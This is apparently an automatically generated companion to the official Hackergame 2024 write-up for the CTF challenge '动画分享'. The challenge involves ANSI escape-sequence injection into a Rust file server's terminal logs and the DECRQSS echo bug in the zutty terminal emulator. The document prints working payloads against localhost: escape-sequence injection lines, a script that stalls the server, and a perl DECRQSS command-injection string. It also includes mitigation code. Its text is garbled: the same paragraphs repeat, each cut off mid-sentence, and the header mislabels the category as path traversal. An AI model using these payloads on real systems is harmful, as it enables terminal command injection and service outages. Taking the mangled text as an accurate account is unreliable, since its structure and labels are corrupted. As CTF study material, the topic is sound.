# 动画分享

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3D84E80157A088DE`
> Repository: USTC-Hackergame/hackergame2024-writeups
> Original path: official/动画分享/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/official/动画分享/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `path_traversal`
**Platform:** Unknown
**Difficulty:** 

## Description

题目分类：general 题目分值：只要不停下 HTTP 服务，响应就会不断延伸（200）+ 希望的终端模拟器，连接着我们的羁绊（250） 为了给同学分享动画片，小 T 启动了自己之前用超安全的 Rust 语言写的 Web server，允许你访问「当前目录」的文件，当然了，flag 可不在当前目录。不过因为快到饭点了，小 T 还没来得及复制视频文件到对应的目录，于是就只在自己最常使用的、几年前编译的某祖传终端模拟器里面跑起了自己的 fileserver，然后就去锁屏吃饭了。 小 T：「诶，我不过就分享个文件，而且目录里面也没别的东西，所以没关系吧～而且我特地搞了个 chroot，就算我真写出了什么漏洞，你也休想看到我的 flag！」 请提交一个程序，题目环境会在模拟小 T 的环境运行之后，降权运行你的程序： 如果你能让小 T 的 fileserver 无法正常响应请求（例如让 fileserver 退出），你可以获得第一小题的 flag。 第二小题的 flag 在 /flag2，你需要想办法得到这个文件的内容。 环境限制总 PID 数为 64。 题目附件下载 打开/下载题目

## Concept

题目分类：general 题目分值：只要不停下 HTTP 服务，响应就会不断延伸（200）+ 希望的终端模拟器，连接着我们的羁绊（250） 为了给同学分享动画片，小 T 启动了自己之前用超安全的 Rust 语言写的 Web server，允许你访问「当前目录」的文件，当然了，flag 可不在当前目录。不过因为快到饭点了，小 T 还没来得及复制视频文件到对应的目录，于是就只在自己最常使用的、几年前编译的某祖传终端模拟器里面跑起了自己的 fileserver，然后就去锁屏吃饭了。 小 T：「诶，我不过就分享个文件，而且目录里面也没别的东西，所以没关系吧～而且我特地搞了个 chroot，就算我真写出了什么漏洞，你也休想看到我的 flag！」 请提交一个程序，题目环境会在模拟小 T 的环境运行之后，降权运行你的程序： 如果你能让小 T 的 fileserver 无法正常响应请求（例如让 fileserver 退出），你可以获得第一小题的 flag。 第二小题的 flag 在 /flag2，你需要想办法得到这个文件的内容。 环境限制总 PID 数为 64。 题目附件下载 打开/下载题目

## Objective

Reproduce the documented solution for 动画分享 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 前言
- 前言 (command 2)
- 前言 (command 3)
- Flag 1

## Tools

netcat, python, git

## Phases

### analysis: 前言

本题事实上是「LESS 文件查看器在线版」这道题的副产物。因为我当时看到 less 那道题目的时候，第一反应是 ANSI，所以去搜索了一些和 ANSI 转义字符相关的问题，因此有了这道题。 如果希望了解更多，强烈推荐观看 DEF CON 31 的以下两个讲座： "Weaponizing Plain Text ANSI Escape Sequences as a Forensic Nightmare"（YouTube, Slides） "Terminally Owned - 60 Years of Escaping"（YouTube, Slides） 本题的原型是 Python http.server 没有处理 HTTP 请求第一行的 ANSI 转义字符，结果在特定的终端模拟器下会导致 RCE 的问题。但是因为测试发现这个 payload 不太能够很稳定地触发，因此 Python http.server 改成了一个 Rust 的 naive 单线程的实现，同时使得第一小问的难度降低很多。 但是，就算终端模拟器没有 bug，接受任意用户输入并且输出的终端应用也还是需要做好过滤，否则很容易迷

```bash
printf "GET /dangerous?\e[10Dindex.html HTTP/1.0\r\n\r\n" | nc 127.0.0.1 8000
```

### analysis: 前言 (command 2)

本题事实上是「LESS 文件查看器在线版」这道题的副产物。因为我当时看到 less 那道题目的时候，第一反应是 ANSI，所以去搜索了一些和 ANSI 转义字符相关的问题，因此有了这道题。 如果希望了解更多，强烈推荐观看 DEF CON 31 的以下两个讲座： "Weaponizing Plain Text ANSI Escape Sequences as a Forensic Nightmare"（YouTube, Slides） "Terminally Owned - 60 Years of Escaping"（YouTube, Slides） 本题的原型是 Python http.server 没有处理 HTTP 请求第一行的 ANSI 转义字符，结果在特定的终端模拟器下会导致 RCE 的问题。但是因为测试发现这个 payload 不太能够很稳定地触发，因此 Python http.server 改成了一个 Rust 的 naive 单线程的实现，同时使得第一小问的难度降低很多。 但是，就算终端模拟器没有 bug，接受任意用户输入并且输出的终端应用也还是需要做好过滤，否则很容易迷

Documented artifact:
GET /index.html HTTP/1.0

### analysis: 前言 (command 3)

本题事实上是「LESS 文件查看器在线版」这道题的副产物。因为我当时看到 less 那道题目的时候，第一反应是 ANSI，所以去搜索了一些和 ANSI 转义字符相关的问题，因此有了这道题。 如果希望了解更多，强烈推荐观看 DEF CON 31 的以下两个讲座： "Weaponizing Plain Text ANSI Escape Sequences as a Forensic Nightmare"（YouTube, Slides） "Terminally Owned - 60 Years of Escaping"（YouTube, Slides） 本题的原型是 Python http.server 没有处理 HTTP 请求第一行的 ANSI 转义字符，结果在特定的终端模拟器下会导致 RCE 的问题。但是因为测试发现这个 payload 不太能够很稳定地触发，因此 Python http.server 改成了一个 Rust 的 naive 单线程的实现，同时使得第一小问的难度降低很多。 但是，就算终端模拟器没有 bug，接受任意用户输入并且输出的终端应用也还是需要做好过滤，否则很容易迷

```bash
# 控制一下图片大小
img2sixel -w 10% -h 10% ./DVwyApZVQAIurns.png > /tmp/sixel
printf "GET /%s HTTP/1.0\r\n\r\n" "$(cat /tmp/sixel)" | nc 127.0.0.1 8000
```

### flag_recovery: Flag 1

可以轻松注意到这个 Rust 代码是这样处理传入连接的： 没有异步、没有线程，因此只要开一个连接，然后什么都不发送，就可以卡住了。为了让 server.py 能走后续流程，需要先 fork 一个进程出来，在子进程里面创建这个连接然后睡大觉，父进程稍等一会退出即可。 一个简单的 Python 版本如下： 所以 Flag 1 事实上是送分用的。 不过，结合上面提到的 ANSI 转义符号，有另一种方法可以同时得到 Flag 1 和 Flag 2。

```rust
for stream in listener.incoming() {
    match stream {
        Ok(stream) => {
            handle_connection(stream);
        }
        Err(e) => {
            eprintln!("Connection failed: {}", e);
        }
    }
}
```

### flag_recovery: Flag 1 (command 2)

可以轻松注意到这个 Rust 代码是这样处理传入连接的： 没有异步、没有线程，因此只要开一个连接，然后什么都不发送，就可以卡住了。为了让 server.py 能走后续流程，需要先 fork 一个进程出来，在子进程里面创建这个连接然后睡大觉，父进程稍等一会退出即可。 一个简单的 Python 版本如下： 所以 Flag 1 事实上是送分用的。 不过，结合上面提到的 ANSI 转义符号，有另一种方法可以同时得到 Flag 1 和 Flag 2。

```python
#!/usr/bin/python3
import multiprocessing
import socket
import time

def connect_and_sleep():
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
            s.connect(('127.0.0.1', 8000))
            print(f"Connected to 127.0.0.1:8000 - PID: {multiprocessing.current_process().pid}")
            while True:
                time.sleep(3600)
    except Exception as e:
        print(f"Connection failed: {e}")

if __name__ == "__main__":
    p = multiprocessing.Process(target=connect_and_sleep)
    p.start()
    time.sleep(1)
    print("done")
```

### flag_recovery: Flag 2

Dockerfile 中构建有缺陷的终端模拟器的命令如下： 因此可以检查 shortlog 页面，看看 0.12 以上的版本修了什么问题： 可以注意到 commit bde7458c60a7bafe08bbeaafbf861eb865edfa38： 搜索可以发现这是在实现终端模拟器时的一个常犯的错误，最初于 2008 年在 xterm 上被发现并修复，但是后续在包括本例的 zutty，以及 macOS 下最流行的终端模拟器 iTerm2（CVE-2022-45872）上都出现过。 DECRQSS 为 "DEC Request Selection or Setting"，允许程序获取一些像光标状态之类的终端信息。终端在收到 DECRQSS 之后，需要返回 DECRPSS 消息，其中文档里面有这么一段： Format DCS Ps $ r D ... D ST ... Parameters Ps indicates whether or not the request from the host is valid. Ps Host Request 0 Host's request is v

Documented artifact:
RUN apt update && apt install -y git build-essential python3-dev pkg-config libfreetype-dev libxmu-dev libgles2-mesa-dev && \
    git clone https://git.hq.sig7.se/zutty.git && cd zutty && git checkout 0.12 && \
    ./waf configure && ./waf

### flag_recovery: Flag 2 (command 2)

Dockerfile 中构建有缺陷的终端模拟器的命令如下： 因此可以检查 shortlog 页面，看看 0.12 以上的版本修了什么问题： 可以注意到 commit bde7458c60a7bafe08bbeaafbf861eb865edfa38： 搜索可以发现这是在实现终端模拟器时的一个常犯的错误，最初于 2008 年在 xterm 上被发现并修复，但是后续在包括本例的 zutty，以及 macOS 下最流行的终端模拟器 iTerm2（CVE-2022-45872）上都出现过。 DECRQSS 为 "DEC Request Selection or Setting"，允许程序获取一些像光标状态之类的终端信息。终端在收到 DECRQSS 之后，需要返回 DECRPSS 消息，其中文档里面有这么一段： Format DCS Ps $ r D ... D ST ... Parameters Ps indicates whether or not the request from the host is valid. Ps Host Request 0 Host's request is v

Documented artifact:
Do not echo invalid input on DECRQSS (Request Status String)

Echoing invalid input to the console allows a malicious console
application to invoke an arbitrary command. We now respond to such
invalid requests with a cancel, just like xterm.

Thanks to Carter Sande of duodecima.technology for calling my
attention to this issue.

See also CVE-2008-2383 and the discussion on Debian bug #510030.

### flag_recovery: Flag 2 (command 3)

Dockerfile 中构建有缺陷的终端模拟器的命令如下： 因此可以检查 shortlog 页面，看看 0.12 以上的版本修了什么问题： 可以注意到 commit bde7458c60a7bafe08bbeaafbf861eb865edfa38： 搜索可以发现这是在实现终端模拟器时的一个常犯的错误，最初于 2008 年在 xterm 上被发现并修复，但是后续在包括本例的 zutty，以及 macOS 下最流行的终端模拟器 iTerm2（CVE-2022-45872）上都出现过。 DECRQSS 为 "DEC Request Selection or Setting"，允许程序获取一些像光标状态之类的终端信息。终端在收到 DECRQSS 之后，需要返回 DECRPSS 消息，其中文档里面有这么一段： Format DCS Ps $ r D ... D ST ... Parameters Ps indicates whether or not the request from the host is valid. Ps Host Request 0 Host's request is v

```bash
perl -e 'print "\eP\$q\nbad-command\n\e\\"'
```

### analysis: 缓解方法

Python 的 http.server 的问题在 2022 年底修复。如果你使用的是最新小版本的 3.7 以及以上的话，那么就没有问题。不过有点糟糕的是，Debian 11 的 Python 3.9.2 还没有移植这个修复，Debian 12 的 3.11.2 是好的。 参考代码如下：

**Expected:** # https://github.com/python/cpython/blob/a3443c0e22a8623afe4c0518433b28afbc3a6df6/Lib/http/server.py#L577
_control_char_table = str.maketrans(
        {c: fr'\x{c:02x}' for c in itertools.chain(range(0x20), range(0x7f,0xa0))})
_control_char_table[ord('\\')] = r'\\'

def sanitize_log(message: str) -> str:
    return message.translate(_control_char_table)

### analysis: 附注

比赛的时候收到了一封邮件咨询为什么上传的 Python 脚本会 executable not found。看录屏文件发现是因为文件是 CRLF 的，然后 shebang 实际上就变成了： 而 python\r 这个文件是不存在的。但是又不能给提示，所以很遗憾。

```bash
#!/usr/bin/python\r
```

## Source

- Repository: `USTC-Hackergame/hackergame2024-writeups`
- Path: `official/动画分享/README.md`
- Commit: `deb6fa3f906e2d0e905f5de5b12757d89f54f812`
- URL: https://github.com/USTC-Hackergame/hackergame2024-writeups/blob/deb6fa3f906e2d0e905f5de5b12757d89f54f812/official/动画分享/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
